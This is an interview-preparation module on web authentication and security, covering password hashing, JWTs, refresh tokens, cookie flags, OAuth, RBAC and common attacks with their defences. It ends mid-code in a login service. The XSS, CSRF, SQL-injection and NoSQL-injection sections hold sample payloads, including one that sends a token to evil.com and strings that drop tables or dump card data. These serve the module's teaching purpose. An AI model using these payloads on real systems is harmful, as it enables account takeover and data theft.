# Module 6 · Authentication, Authorization & Web Security

> Must-know: **authN vs authZ**, **bcrypt + salt**, **JWT structure**, **access + refresh tokens**, **cookie flags (HttpOnly/Secure/SameSite)**, **where to store tokens**, **XSS, CSRF, SQL injection**. The complete secure login architecture is §12.14.

---

## 12.1 Authentication vs Authorization — 🔴 P1

```mermaid
flowchart LR
    R["Request: DELETE /api/orders/55"] --> AN{"AUTHENTICATION<br/>Who are you?<br/>(verify JWT / session)"}
    AN -->|"invalid / missing"| E401["401 Unauthorized"]
    AN -->|"user 42, role customer"| AZ{"AUTHORIZATION<br/>Are you allowed?<br/>(role + ownership)"}
    AZ -->|"order 55 belongs to user 77"| E403["403 Forbidden<br/>(or 404 to hide existence)"]
    AZ -->|"allowed"| OK["200 / 204"]
```

| | Authentication (authN) | Authorization (authZ) |
|---|---|---|
| Question | **Who are you?** | **What are you allowed to do?** |
| Happens | First | After authentication |
| Mechanisms | Password, OTP, OAuth/OIDC login, passkeys, MFA | Roles (RBAC), permissions, ownership checks, policies (ABAC) |
| Failure code | **401** | **403** |
| Analogy | Showing your ID at the airport | Your boarding pass decides which plane/lounge |

🗣️ **Say:** "Authentication verifies identity: who is making this request, via a password, OTP, or an OAuth login, and results in a session or token. Authorization decides what that identity can do, using roles, permissions, and ownership checks. A missing or invalid credential is a 401; a valid user trying something they're not allowed to do is a 403. And authorization must be checked on the server for every request. The most common real-world bug is forgetting the ownership check, so user A can read user B's order by changing the ID."

---

## 12.2 Password Hashing: bcrypt & Salt — 🔴 P1

### Visual

```mermaid
flowchart LR
    subgraph Register
        P1["password: 'Secret@123'"] --> S1["generate random SALT<br/>(16 bytes)"]
        S1 --> H1["bcrypt(password + salt, cost=12)<br/>2^12 rounds → deliberately SLOW (~250ms)"]
        H1 --> DB1["store: $2b$12$saltsaltsalt...hashhashhash<br/>(algorithm, cost, salt, hash in ONE string)"]
    end
    subgraph Login
        P2["entered password"] --> C["bcrypt.compare()<br/>extracts salt + cost from stored string,<br/>re-hashes, constant-time compare"]
        DB1 --> C
        C --> R{"match?"}
    end
```

### Why not encryption, plain SHA-256, or no salt?

| Approach | Problem |
|---|---|
| Plaintext | DB leak = every password exposed (and reused on other sites) |
| **Encryption** | Reversible: whoever has the key has all passwords. Passwords should **never** be recoverable |
| Fast hash (MD5/SHA-256) | GPUs compute **billions/sec** → brute force & dictionary attacks are trivial |
| Hash **without salt** | Same password → same hash → **rainbow tables** (precomputed hash lookups) and one crack reveals all users with that password |
| ✅ **Slow, salted, adaptive hash** (bcrypt, scrypt, **Argon2id**) | Unique salt per user defeats rainbow tables; tunable **cost factor** keeps brute force expensive as hardware improves |

- **Salt:** random value unique per password, stored alongside the hash (it's not secret). Purpose: identical passwords produce different hashes.
- **Cost / work factor:** bcrypt cost 12 = 2¹² iterations. Increase over time; rehash on login when cost changes.
- **Pepper (optional):** an app-wide secret added before hashing, stored outside the DB (e.g. in a secrets manager).
- **OWASP guidance:** **Argon2id** is the first choice (memory-hard → resists GPU/ASIC); bcrypt (cost ≥ 10) is fine and very common. bcrypt only uses the first **72 bytes** of input.

```js
import bcrypt from 'bcrypt';          // native, async, uses libuv thread pool (bcryptjs is pure JS → blocks event loop)
const COST = 12;

const passwordHash = await bcrypt.hash(plainPassword, COST);    // salt generated & embedded automatically
const ok = await bcrypt.compare(attempt, user.passwordHash);    // constant-time comparison
```

### 🗣️ What to say
**30 sec:** "Passwords must be hashed, never encrypted or stored plainly, with a slow, salted algorithm like bcrypt or Argon2. The salt is a random value per user that makes identical passwords hash differently and defeats rainbow tables. The cost factor makes each hash deliberately slow, a few hundred milliseconds, so brute-forcing leaked hashes is impractical. On login, bcrypt reads the salt and cost from the stored hash, re-hashes the attempt, and compares in constant time."

**60 sec:** Add: why fast hashes like SHA-256 are wrong (GPU speed), bcrypt's 72-byte limit, Argon2id as OWASP's top recommendation, raising the cost over time and rehashing on login, and in Node using the native async `bcrypt` so hashing runs on the thread pool instead of blocking the event loop.

### ↪️ Follow-ups
- **Q: Where is the salt stored?** In the same string as the hash (`$2b$12$<22-char salt><31-char hash>`). It doesn't need to be secret.
- **Q: How do you prevent user enumeration on login?** Same generic error ("Invalid email or password") and similar response time for unknown emails (compare against a dummy hash).

---

## 12.3 JWT (JSON Web Token) Structure — 🔴 P1

### Visual

```mermaid
flowchart LR
    T["eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9 . eyJzdWIiOiI0MiIsInJvbGUiOiJjdXN0b21lciIsImV4cCI6MTczMzg0MDkwMH0 . SflKxwRJSMeKKF2QT4fwpMeJf36POk6yJV_adQssw5c"]
    T --> H["HEADER (base64url)<br/>{ alg: 'HS256', typ: 'JWT' }"]
    T --> P["PAYLOAD (base64url) — NOT encrypted!<br/>{ sub: '42', role: 'customer',<br/>iat: 1733840000, exp: 1733840900,<br/>iss: 'shop-api', aud: 'shop-web' }"]
    T --> S["SIGNATURE<br/>HMACSHA256(base64url(header) + '.' + base64url(payload), SECRET)"]
```

- **Header:** algorithm and type.
- **Payload (claims):** registered claims `sub` (subject / user id), `exp` (expiry), `iat` (issued at), `iss` (issuer), `aud` (audience), `jti` (token id), plus custom claims (`role`).
- **Signature:** proves the token was issued by someone holding the key and **hasn't been modified**. Change one character of the payload → signature check fails.
- **Signed ≠ encrypted.** Anyone can base64-decode the payload (try jwt.io). **Never put secrets/PII** in it. (JWE exists for encryption but is rarely used.)

| Algorithm | Key | Use when |
|---|---|---|
| **HS256** (HMAC) | One shared secret signs & verifies | Single service issues and verifies |
| **RS256 / ES256** (asymmetric) | Private key signs; **public key verifies** (published via JWKS) | Many services verify tokens issued by one auth server (microservices, OAuth/OIDC providers) |

```js
import jwt from 'jsonwebtoken';

const accessToken = jwt.sign(
  { sub: String(user.id), role: user.role },
  process.env.JWT_SECRET,
  { expiresIn: '15m', issuer: 'shop-api', audience: 'shop-web' }
);

const payload = jwt.verify(token, process.env.JWT_SECRET, {
  algorithms: ['HS256'],              // ⚠️ pin the algorithm (prevents alg:none / algorithm-confusion attacks)
  issuer: 'shop-api', audience: 'shop-web',
});                                    // throws TokenExpiredError / JsonWebTokenError
```

**JWT pros:** stateless verification (no DB lookup per request), works across services and domains, carries claims.
**JWT cons:** **can't be revoked** before `exp` without extra state (denylist / short expiry + refresh tokens), larger than a session ID, stale claims (role changed but token still says admin until it expires), easy to misuse (long expiry, stored in localStorage).

### 🗣️ What to say
**30 sec:** "A JWT has three base64url parts separated by dots: a header with the algorithm, a payload with claims like the user ID, role, and expiry, and a signature computed over the first two with a secret or private key. The server verifies the signature and expiry on each request, so it doesn't need a session lookup. The payload is only encoded, not encrypted, so it must never contain secrets."

**60 sec:** "The main weakness is revocation: a stolen JWT stays valid until it expires. So I keep access tokens short-lived, around 15 minutes, and pair them with a refresh token that's stored server-side and can be revoked. I pin the accepted algorithm during verification to avoid algorithm-confusion attacks, validate issuer and audience, and use asymmetric RS256 or ES256 when multiple services need to verify tokens without sharing a signing secret."

---

## 12.4 Access Tokens vs Refresh Tokens — 🔴 P1

### Visual: token lifecycle with rotation

```mermaid
sequenceDiagram
    participant B as Browser (React)
    participant API as API
    participant DB as DB (refresh_tokens table)
    B->>API: POST /auth/login with email and password
    API->>DB: store hash(refreshToken R1), family F1, expires in 7d
    API-->>B: Set-Cookie access=A1 (15 min) and refresh=R1 (7 d, Path /api/auth)
    B->>API: GET /api/orders (cookie A1)
    API-->>B: 200
    Note over B: 15 minutes later A1 expires
    B->>API: GET /api/orders (A1 expired)
    API-->>B: 401 token expired
    B->>API: POST /api/auth/refresh (cookie R1)
    API->>DB: R1 valid and unused? mark R1 used, store R2 in family F1
    API-->>B: Set-Cookie access=A2 and refresh=R2 (ROTATION)
    B->>API: retry GET /api/orders with A2
    API-->>B: 200
    Note over B,DB: If a stolen R1 is replayed later, REUSE DETECTED, revoke whole family F1, user must log in again
```

| | **Access token** | **Refresh token** |
|---|---|---|
| Purpose | Authorize API calls | Obtain new access tokens |
| Lifetime | **Short**: 5–15 min | **Long**: days–weeks |
| Sent with | Every API request | Only to `/auth/refresh` |
| Format | Usually JWT (stateless verify) | Usually **opaque random string**, stored **hashed in DB** |
| Revocable | Not before expiry (that's why it's short) | ✅ delete/revoke in DB (logout, password change, theft) |
| If stolen | Damage limited to minutes | Rotation + reuse detection limits damage |

**Rotation:** each refresh returns a **new** refresh token and invalidates the old one. **Reuse detection:** if an already-used refresh token is presented, someone has a stolen copy → revoke the entire token family.

🗣️ **30 sec:** "The access token is short-lived and sent with every request, so if it leaks the damage window is small and the server can verify it statelessly. The refresh token is long-lived but used only to get new access tokens; it's stored server-side so it can be revoked, for example on logout or password change. Together they give both performance and revocability."

🗣️ **60 sec:** "I store the refresh token in an HttpOnly, Secure, SameSite cookie scoped to the refresh path, and I rotate it on every use: the old one is invalidated and a new one issued. If an old one is ever reused, that signals theft, so I revoke the whole token family and force re-login. On the frontend, an API-client interceptor catches a 401, calls refresh once (de-duplicating concurrent refreshes), and retries the original request."

---

## 12.5 Cookies: HttpOnly, Secure, SameSite — 🔴 P1

```http
Set-Cookie: access_token=eyJ...; HttpOnly; Secure; SameSite=Lax; Path=/; Max-Age=900
Set-Cookie: refresh_token=9f8c...; HttpOnly; Secure; SameSite=Strict; Path=/api/auth; Max-Age=604800
```

| Attribute | What it does | Protects against |
|---|---|---|
| **HttpOnly** | JavaScript **cannot read** the cookie (`document.cookie` hides it) | Token theft via **XSS** |
| **Secure** | Sent **only over HTTPS** | Sniffing on insecure networks |
| **SameSite=Strict** | Never sent on cross-site requests (even clicking a link from another site) | **CSRF** (strongest; can hurt UX on inbound links) |
| **SameSite=Lax** | Sent on top-level **GET** navigations from other sites, **not** on cross-site POST/iframe/fetch | CSRF for state-changing requests; good default (Chrome's default if unspecified) |
| **SameSite=None** | Sent cross-site; **requires Secure** | Needed for third-party/cross-site embeds (weakest) |
| `Domain` / `Path` | Which hosts/paths receive it | Limit exposure (refresh cookie only to `/api/auth`) |
| `Max-Age` / `Expires` | Lifetime; omitted → session cookie | — |
| `__Host-` prefix | Forces Secure, Path=/, no Domain | Cookie injection from subdomains |

> "Same-site" ≠ "same-origin": `app.shop.com` and `api.shop.com` are **same-site** (same registrable domain `shop.com`) but **cross-origin**. So SameSite cookies still work between your app and API subdomains, but CORS is still needed.

### Where to store tokens in the browser?

| Storage | XSS can steal it? | CSRF risk? | Verdict |
|---|---|---|---|
| `localStorage` / `sessionStorage` | ✅ **Yes**: any injected script reads it | No (not auto-sent) | ❌ Avoid for auth tokens |
| JS memory (variable) | Harder (gone on refresh; XSS can still *use* it while running) | No | ✅ OK for access token, paired with refresh cookie |
| **HttpOnly cookie** | ❌ No (JS can't read it) | ✅ Yes, auto-sent → mitigate with SameSite + CSRF defences | ✅ **Recommended** for web apps |

🗣️ **Say:** "For browser apps I keep tokens in HttpOnly, Secure, SameSite cookies. HttpOnly means injected JavaScript can't read them, Secure means they only travel over HTTPS, and SameSite=Lax or Strict stops the browser from attaching them to cross-site POST requests, which mitigates CSRF. I avoid localStorage for tokens because any XSS can read it. XSS is still dangerous with cookies, since a script can make requests as the user, but it can't exfiltrate a long-lived credential."

---

## 12.6 Session-Based vs Token-Based Authentication — 🔴 P1

```mermaid
sequenceDiagram
    participant B as Browser
    participant S as Server
    participant R as Redis (session store)
    Note over B,R: SESSION-BASED (stateful)
    B->>S: POST /login
    S->>R: SET sess:a8f3 = userId 42, role, exp 30 min
    S-->>B: Set-Cookie sid=a8f3 (HttpOnly)
    B->>S: GET /orders (cookie sid=a8f3)
    S->>R: GET sess:a8f3
    R-->>S: userId 42
    S-->>B: 200
    Note over B,R: Logout: DEL sess:a8f3, revoked instantly
    Note over B,S: JWT-BASED (stateless)
    B->>S: GET /orders (JWT in cookie or header)
    S->>S: verify signature + exp, no lookup
    S-->>B: 200
```

| | Session (stateful) | JWT (stateless) |
|---|---|---|
| Server state | Session store (Redis/DB) | None for access tokens |
| Per-request cost | Store lookup (~1 ms with Redis) | Signature verification (CPU only) |
| Revocation | ✅ Instant | ❌ Wait for expiry (mitigate with short TTL + refresh) |
| Horizontal scaling | Shared store needed | Trivial |
| Cross-domain / microservices / mobile | Harder | ✅ Natural |
| Best for | Monolithic web apps, admin panels, banking (instant logout) | APIs consumed by many clients/services, SSO |

🗣️ **Say:** "With sessions, the server stores session data, typically in Redis, and the browser holds only a random session ID in an HttpOnly cookie. Revocation is instant and the cookie is tiny, but every request needs a store lookup. With JWTs, the token itself carries signed claims, so any service can verify it without a lookup, which suits microservices and mobile clients, but revocation is hard. Many production systems combine them: short-lived JWT access tokens plus server-side, revocable refresh tokens. For a single web app, plain sessions in Redis are a perfectly good, often simpler choice."

---

## 12.7 OAuth 2.0 & OpenID Connect — 🟡 P2

### Visual: Authorization Code flow with PKCE ("Login with Google")

```mermaid
sequenceDiagram
    autonumber
    participant U as User
    participant App as Shop App (client)
    participant G as Google (Authorization Server)
    participant API as Shop Backend
    U->>App: click Login with Google
    App->>App: create code_verifier (random) and code_challenge = SHA256(verifier), plus state
    App->>G: redirect to /authorize with client_id, redirect_uri, scope openid email profile, state, code_challenge
    G->>U: login + consent screen (Shop wants your email and profile)
    U->>G: approve
    G->>App: redirect to callback with code and state
    App->>App: check state matches (CSRF protection)
    App->>API: send code (+ code_verifier)
    API->>G: POST /token with code, code_verifier, client_secret
    G-->>API: access_token + id_token (JWT with sub, email) + refresh_token
    API->>API: verify id_token signature via Google JWKS, find or create user
    API-->>App: set OUR own session or JWT cookies
```

| Term | Meaning |
|---|---|
| **Resource owner** | The user |
| **Client** | Your app requesting access |
| **Authorization server** | Issues tokens (Google, Auth0, Cognito, Keycloak) |
| **Resource server** | API holding the user's data (Google Drive API) |
| **Scopes** | What access is requested (`email`, `drive.readonly`) |
| **Authorization code** | Short-lived, one-time code exchanged server-side for tokens |
| **PKCE** | Proof Key for Code Exchange: binds the code to the client that started the flow; required for SPAs/mobile, recommended for all |
| `state` | Random value to prevent CSRF on the callback |

- **OAuth 2.0 = authorization (delegated access)**: "let this app read my Google Drive" without sharing your password.
- **OpenID Connect (OIDC) = authentication layer on top of OAuth 2.0**: adds the **ID token** (a JWT about *who the user is*) and `/userinfo`. "Login with Google" is OIDC.
- **Deprecated:** Implicit flow (tokens in URL fragment) and Resource Owner Password flow. Use Authorization Code + PKCE. Client Credentials flow is for machine-to-machine.

🗣️ **Say:** "OAuth 2.0 is a delegation protocol: it lets a user grant an app limited access to their data on another service without sharing their password, using scoped access tokens. OpenID Connect builds authentication on top by adding an ID token, which is what 'Login with Google' uses. The recommended flow is Authorization Code with PKCE: the app redirects to Google, the user consents, Google redirects back with a one-time code, and the backend exchanges that code, plus the PKCE verifier and client secret, for tokens. Then I verify the ID token, find or create the user, and issue my own session."

---

## 12.8 Role-Based Access Control (RBAC) — 🟡 P2

```mermaid
flowchart LR
    U1["user: Asha"] --> R1["role: admin"]
    U2["user: Ravi"] --> R2["role: seller"]
    U3["user: Meera"] --> R3["role: customer"]
    R1 --> P1["product:write"] & P2["order:read:any"] & P3["user:manage"]
    R2 --> P1b["product:write (own)"] & P4["order:read:own-shop"]
    R3 --> P5["order:create"] & P6["order:read:own"]
```

```js
const PERMISSIONS = {
  admin:    ['product:write', 'order:read:any', 'order:refund', 'user:manage'],
  seller:   ['product:write:own', 'order:read:own-shop'],
  customer: ['order:create', 'order:read:own', 'review:write'],
};

export const requirePermission = (perm) => (req, res, next) => {
  if (!req.user) return next(new AppError(401, 'Not authenticated'));
  if (!PERMISSIONS[req.user.role]?.includes(perm)) return next(new AppError(403, 'Forbidden'));
  next();
};

// ⚠️ RBAC is not enough: ALWAYS check OWNERSHIP (prevents IDOR: Insecure Direct Object Reference)
router.get('/orders/:id', authenticate, async (req, res) => {
  const order = await db.query(
    'SELECT * FROM orders WHERE id = $1 AND (user_id = $2 OR $3)',   // scope query to the user
    [req.params.id, req.user.id, req.user.role === 'admin']);
  if (!order.rows[0]) throw new AppError(404, 'Order not found');   // 404 hides existence
  res.json(order.rows[0]);
});
```

🗣️ **Say:** "RBAC assigns users to roles and roles to permissions, so instead of checking 'is admin' everywhere, I check a permission like `order:refund` in middleware. But roles alone aren't enough: broken access control is OWASP's number-one risk, usually IDOR, where a user changes `/orders/55` to `/orders/56`. So every query for user-owned data is scoped to the user ID. For more complex rules, like 'sellers can edit their own products during business hours', I'd move to attribute- or policy-based access control."

---

## 12.9 XSS (Cross-Site Scripting) — 🔴 P1

```mermaid
sequenceDiagram
    participant A as Attacker
    participant S as Shop server
    participant V as Victim browser
    A->>S: posts product review containing an img tag with onerror that sends document.cookie to evil.com
    S->>S: stores review as-is (no encoding)
    V->>S: opens product page
    S-->>V: HTML includes the raw review
    V->>V: browser executes attacker's script in shop.com's origin
    V->>A: steals tokens from localStorage, or makes requests as the victim
```

1. **How it works:** attacker gets **their JavaScript to run in your site's origin** in another user's browser. Types:
   - **Stored:** saved in DB (reviews, comments, profile name) and served to everyone.
   - **Reflected:** in the URL and echoed in the response (`/search?q=<script>…`), victim tricked into clicking.
   - **DOM-based:** client JS writes untrusted data into the DOM (`el.innerHTML = location.hash`).
2. **Example:** review text `<img src=x onerror="fetch('https://evil.com?c='+localStorage.token)">`.
3. **Why dangerous:** the script runs **as your site**: reads localStorage tokens, makes authenticated API calls (change email → account takeover), keylogs payment forms, defaces pages, spreads (worm).
4. **Prevention:**
   - **Output encoding/escaping** by context. **React escapes `{}` output automatically.**
   - Avoid `dangerouslySetInnerHTML` / `innerHTML`; if you must render HTML (rich text), **sanitize with DOMPurify**.
   - Validate URL schemes for user-provided links (`href`): allow only `http:`/`https:`, block `javascript:`.
   - **Content Security Policy** header: `script-src 'self'` blocks inline/injected scripts (defence in depth).
   - **HttpOnly cookies** so tokens can't be read.
   - Validate input (types/lengths), set `Content-Type` correctly, use `textContent` in vanilla JS.

```jsx
<p>{review.text}</p>                                            // ✅ escaped by React
<div dangerouslySetInnerHTML={{ __html: review.html }} />       // ❌ XSS
<div dangerouslySetInnerHTML={{ __html: DOMPurify.sanitize(review.html) }} />  // ✅ sanitized
<a href={user.website}>site</a>                                 // ⚠️ validate: javascript:alert(1) is a URL
```

🗣️ **Say:** "XSS is when an attacker gets their script to execute in our site's origin in someone else's browser: stored, like a malicious product review; reflected, from a crafted URL; or DOM-based, from client code writing untrusted input into the DOM. It's dangerous because the script acts as the user: it can read localStorage, call our APIs with their cookies, or capture card details. Prevention is layered: React escapes output by default, so I avoid `dangerouslySetInnerHTML` or sanitize with DOMPurify; I validate link URLs; I set a strict Content Security Policy; and auth tokens live in HttpOnly cookies so they can't be read even if XSS happens."

---

## 12.10 CSRF (Cross-Site Request Forgery) — 🔴 P1

```mermaid
sequenceDiagram
    participant V as Victim (logged in to bank.com)
    participant E as evil.com
    participant B as bank.com
    V->>E: visits evil.com (in another tab)
    E-->>V: page with hidden auto-submitting form, POST bank.com/transfer to=attacker amount=50000
    V->>B: browser sends POST /transfer AND auto-attaches bank.com session cookie
    B->>B: valid cookie, so it looks legitimate
    B-->>V: transfer done 😱
    Note over V,B: With SameSite=Lax/Strict the cookie is NOT attached to this cross-site POST, so the request is unauthenticated and blocked
```

1. **How it works:** the browser **automatically attaches cookies** to requests to a domain, regardless of which site initiated them. A malicious site makes the victim's browser send a state-changing request to your site.
2. **Example:** hidden form on evil.com posting to `bank.com/transfer`; or `<img src="https://shop.com/api/account/delete">` (if a GET changes state!).
3. **Why dangerous:** performs actions **as the user** without their knowledge: transfer money, change email/password, place orders. The attacker can't *read* the response (SOP), but doesn't need to.
4. **Prevention:**
   - **SameSite=Lax/Strict cookies** (main modern defence).
   - **CSRF tokens:** synchronizer token (random per session, embedded in forms, verified server-side) or **double-submit cookie** (token in a readable cookie + header; server compares).
   - **Check `Origin`/`Referer` headers** on state-changing requests.
   - Require a **custom header** / `Content-Type: application/json` (cross-site forms can't set these without a CORS preflight, which your CORS policy rejects).
   - **Never change state with GET.**
   - Note: header-based tokens (`Authorization: Bearer`) aren't auto-attached, so they're not CSRF-prone (but are XSS-exposed if stored in JS-readable storage).

🗣️ **Say:** "CSRF exploits the browser automatically attaching cookies: a malicious site makes the user's browser send a state-changing request to our site, like a transfer, and the request carries their valid session cookie. The attacker can't read the response, but the action still happens. Since I use cookie auth, I defend with SameSite=Lax or Strict cookies, verify the Origin header on mutations, never mutate state on GET, and for higher-risk apps add CSRF tokens, either synchronizer tokens or the double-submit pattern. Requiring JSON bodies also helps, since a cross-site form can't send them without a CORS preflight that we reject."

| | XSS | CSRF |
|---|---|---|
| Attacker's code runs | **In your site's origin** | On **their** site |
| Exploits | Trust the **user** has in your site's content | Trust your **site** has in the user's browser (cookies) |
| Can read responses | ✅ | ❌ |
| Main defences | Escape output, sanitize, CSP, HttpOnly | SameSite, CSRF tokens, Origin checks |

---

## 12.11 SQL Injection — 🔴 P1

```js
// ❌ VULNERABLE: string concatenation
const sql = `SELECT * FROM users WHERE email = '${req.body.email}' AND password_hash = '${hash}'`;
// Attacker email: admin@shop.com' --
// → SELECT * FROM users WHERE email = 'admin@shop.com' --' AND password_hash = '...'
//   everything after -- is a comment → logs in as admin without a password
// Attacker search: ' UNION SELECT card_number, cvv FROM payments --   → data exfiltration
// Attacker: '; DROP TABLE orders; --                                  → destruction

// ✅ SAFE: parameterized query / prepared statement
const { rows } = await pool.query('SELECT * FROM users WHERE email = $1', [req.body.email]);
// The DB receives the query structure and the value SEPARATELY → the value is never parsed as SQL.
```

1. **How it works:** untrusted input is concatenated into a SQL string, so input can **change the query's structure**.
2. **Why dangerous:** authentication bypass, reading any table (UNION), modifying/deleting data, sometimes OS command execution. Has caused some of history's largest breaches.
3. **Prevention:**
   - **Parameterized queries / prepared statements** everywhere (`$1`, `?`).
   - ORMs/query builders (Prisma, Sequelize, Knex) parameterize by default, but **raw query helpers can still be unsafe** (`sequelize.query(\`...${x}\`)`).
   - **Identifiers can't be parameterized** (column names in ORDER BY, table names) → **whitelist** them (see `SORT_COLUMNS` in `03b`).
   - Input validation (types, lengths) as an extra layer.
   - **Least-privilege DB user** (app user can't `DROP`), no detailed DB errors returned to clients.

🗣️ **Say:** "SQL injection happens when user input is concatenated into a query string, so the input can change the query's structure, for example `' OR 1=1 --` to bypass a login, or a UNION to dump other tables. The fix is parameterized queries: the query text and the values are sent separately, so values are always treated as data, never parsed as SQL. ORMs do this by default, but raw queries and dynamic identifiers like sort columns need care, so I whitelist those. I also run the app with a least-privilege database user and never return raw database errors."

---

## 12.12 NoSQL Injection — 🟡 P2

```js
// ❌ VULNERABLE: request body passed straight into a Mongo query
app.post('/api/reset-password', async (req, res) => {
  const user = await User.findOne({ email: req.body.email, resetToken: req.body.token });
  // Attacker sends JSON: { "email": "victim@x.com", "token": { "$ne": null } }
  // → query becomes resetToken != null → matches → password reset without a valid token!
});
// Login bypass variant: { "email": { "$gt": "" } } → matches the first user in the collection
```

**Why it happens:** JSON bodies (and `?token[$ne]=x` query strings parsed by `qs`) can contain **objects**, and Mongo treats keys starting with `$` as **operators**.

**Prevention:**
- **Validate types with a schema** (Zod: `token: z.string()`) → objects rejected.
- `mongoose.set('sanitizeFilter', true)` (wraps filter values in `$eq`) or explicitly cast `String(value)`.
- Never use `$where` / server-side JS with user input; avoid building queries from raw user objects.

🗣️ **Say:** "NoSQL injection in MongoDB usually means operator injection: if I pass the request body straight into a query, an attacker can send an object like `{ $ne: null }` instead of a string and turn an equality check into 'anything not null', bypassing a token or login check. The fix is strict schema validation so fields must be strings, plus Mongoose's sanitizeFilter, and never building queries from raw user objects or using `$where`."

---

## 12.13 Clickjacking, Rate Limiting/Brute Force, Input Sanitization, HTTPS, Secrets — 🟡 P2

### Clickjacking
1. **How:** attacker loads your site in an **invisible iframe** over their page ("Click to win!"); the user's click actually hits your "Delete account"/"Pay" button.
2. **Danger:** unintended authenticated actions.
3. **Prevent:** `Content-Security-Policy: frame-ancestors 'none'` (or `'self'`) and legacy `X-Frame-Options: DENY` (helmet sets both); re-confirm critical actions.
4. 🗣️ "I prevent clickjacking by forbidding other sites from framing our pages with CSP frame-ancestors and X-Frame-Options, which helmet sets by default."

### Rate limiting & brute-force protection
1. **How the attack works:** credential stuffing (leaked email/password pairs from other sites), password spraying, OTP guessing (a 6-digit OTP = 1M combos).
2. **Prevent:**
   - Per-IP **and** per-account rate limits on login/OTP/reset endpoints (`express-rate-limit` with a Redis store; or at the gateway/WAF).
   - Progressive delays / temporary lockout (careful: lockouts can be abused for DoS → prefer delays + CAPTCHA).
   - **MFA**, breached-password checks (HaveIBeenPwned k-anonymity API), generic error messages, alerting on anomalies.
   - OTPs: short expiry, max attempts, single use.
3. 🗣️ "Login, OTP, and password-reset endpoints get strict rate limits per IP and per account, backed by Redis so limits hold across instances, plus progressive delays or CAPTCHA after failures, generic error messages to avoid user enumeration, and MFA for sensitive accounts."

### Input validation & sanitization

| Term | Meaning | Example |
|---|---|---|
| **Validation** | Reject input that doesn't match expectations | Zod schema: email format, `price > 0`, max lengths, enums |
| **Sanitization** | Clean/transform input to be safe | DOMPurify for HTML, trimming, normalizing Unicode |
| **Output encoding** | Escape at render time for the context (HTML/attribute/URL/SQL) | React JSX escaping, parameterized SQL |

Principle: **validate on input, encode on output, allow-list over block-list**. Don't try to "strip `<script>`" with regex; that loses.

### HTTPS everywhere
TLS for all traffic (see `04` §9.11); **HSTS** header (`Strict-Transport-Security: max-age=31536000; includeSubDomains`); `Secure` cookies; redirect HTTP → HTTPS; TLS internally too in zero-trust setups.

### Secrets management
- Never hardcode secrets or commit `.env` (`.gitignore`; scan with gitleaks/GitHub secret scanning; **if leaked, rotate immediately**: deleting the commit isn't enough).
- Production: **AWS Secrets Manager / SSM Parameter Store / Vault / K8s secrets**, injected at runtime; IAM roles instead of long-lived access keys.
- Separate secrets per environment; least privilege; rotation; never log secrets; **frontend bundles cannot hold secrets** (anything in `VITE_*` is public).

### Security headers (helmet)
`Content-Security-Policy`, `Strict-Transport-Security`, `X-Content-Type-Options: nosniff`, `X-Frame-Options`, `Referrer-Policy`, `Cross-Origin-Opener-Policy`. One line: `app.use(helmet())`.

---

## 12.14 COMPLETE SECURE LOGIN & REGISTRATION ARCHITECTURE — 🔴 P1

### Architecture

```mermaid
flowchart LR
    subgraph Client["React SPA (shop.com)"]
        F["Login / Register forms<br/>(client validation = UX)"]
        AC["apiClient: credentials include,<br/>401 → refresh once → retry"]
        AP["AuthProvider: GET /auth/me on load"]
    end
    subgraph Edge["Edge"]
        WAF["CDN/WAF + TLS (HTTPS only, HSTS)"]
        RL["Rate limiter (Redis):<br/>login 5/15min per IP+email"]
    end
    subgraph API["Express API (api.shop.com)"]
        V["Zod validation"]
        AU["auth.service<br/>bcrypt/argon2, token issue/rotate"]
        MWA["authenticate middleware<br/>verify JWT (pinned alg, iss, aud, exp)"]
        RB["requirePermission + ownership checks"]
    end
    subgraph Data["Data"]
        U[("users<br/>email UNIQUE, password_hash,<br/>role, email_verified_at")]
        RT[("refresh_tokens<br/>token_hash, family_id, user_id,<br/>expires_at, used_at, revoked_at")]
        R[("Redis: rate limits")]
    end
    F --> AC --> WAF --> RL --> V --> AU
    AU --> U
    AU --> RT
    RL --> R
    AC -->|"cookies: access (15m), refresh (7d, Path /api/auth)"| MWA --> RB
```

### Login sequence (Browser → Login API → Password verification → JWT → Secure cookie → Protected API)

```mermaid
sequenceDiagram
    autonumber
    participant B as Browser
    participant API as Express API
    participant RL as Rate limiter (Redis)
    participant DB as PostgreSQL
    B->>API: POST /api/auth/login with email and password (HTTPS)
    API->>RL: check attempts for IP and email
    RL-->>API: under limit
    API->>API: Zod validate body
    API->>DB: SELECT id, password_hash, role FROM users WHERE email = $1
    DB-->>API: user row (or none, then compare against a dummy hash anyway)
    API->>API: bcrypt.compare(password, hash) in constant time
    alt invalid
        API-->>B: 401 Invalid email or password (generic)
    else valid
        API->>API: sign access JWT (15 min, sub, role)
        API->>DB: INSERT refresh_tokens (hash of random token, new family, 7 days)
        API-->>B: 200 user profile + Set-Cookie access (HttpOnly Secure Lax) + refresh (HttpOnly Secure Strict, Path /api/auth)
    end
    B->>API: GET /api/orders (cookies auto-sent)
    API->>API: authenticate: verify JWT then authorize (ownership)
    API-->>B: 200 orders
```

### Database tables
```sql
CREATE TABLE users (
  id                BIGSERIAL PRIMARY KEY,
  email             VARCHAR(255) NOT NULL,
  password_hash     TEXT NOT NULL,
  role              VARCHAR(20) NOT NULL DEFAULT 'customer',
  email_verified_at TIMESTAMPTZ,
  created_at        TIMESTAMPTZ NOT NULL DEFAULT now()
);
CREATE UNIQUE INDEX uq_users_email ON users (LOWER(email));

CREATE TABLE refresh_tokens (
  id          BIGSERIAL PRIMARY KEY,
  user_id     BIGINT NOT NULL REFERENCES users(id) ON DELETE CASCADE,
  token_hash  CHAR(64) NOT NULL UNIQUE,          -- SHA-256 of the token: a DB leak doesn't leak usable tokens
  family_id   UUID NOT NULL,                     -- all rotations from one login share a family
  expires_at  TIMESTAMPTZ NOT NULL,
  used_at     TIMESTAMPTZ,
  revoked_at  TIMESTAMPTZ,
  created_at  TIMESTAMPTZ NOT NULL DEFAULT now()
);
CREATE INDEX idx_refresh_family ON refresh_tokens (family_id);
```

### `auth.service.js`
```js
import bcrypt from 'bcrypt';
import jwt from 'jsonwebtoken';
import { randomBytes, createHash, randomUUID } from 'node:crypto';
import { pool } from '../db/pool.js';
import { AppError } from '../utils/AppError.js';
import { env } from '../config/env.js';

const BCRYPT_COST = 12;
const ACCESS_TTL_SEC = 15 * 60;
const REFRESH_TTL_MS = 7 * 24 * 60 * 60 * 1000;
const DUMMY_HASH = await bcrypt.hash('timing-equalizer', BCRYPT_COST);   // for unknown emails
const sha256 = (s) => createHash('sha256').update(s).digest('hex');

function signAccessToken(user) {
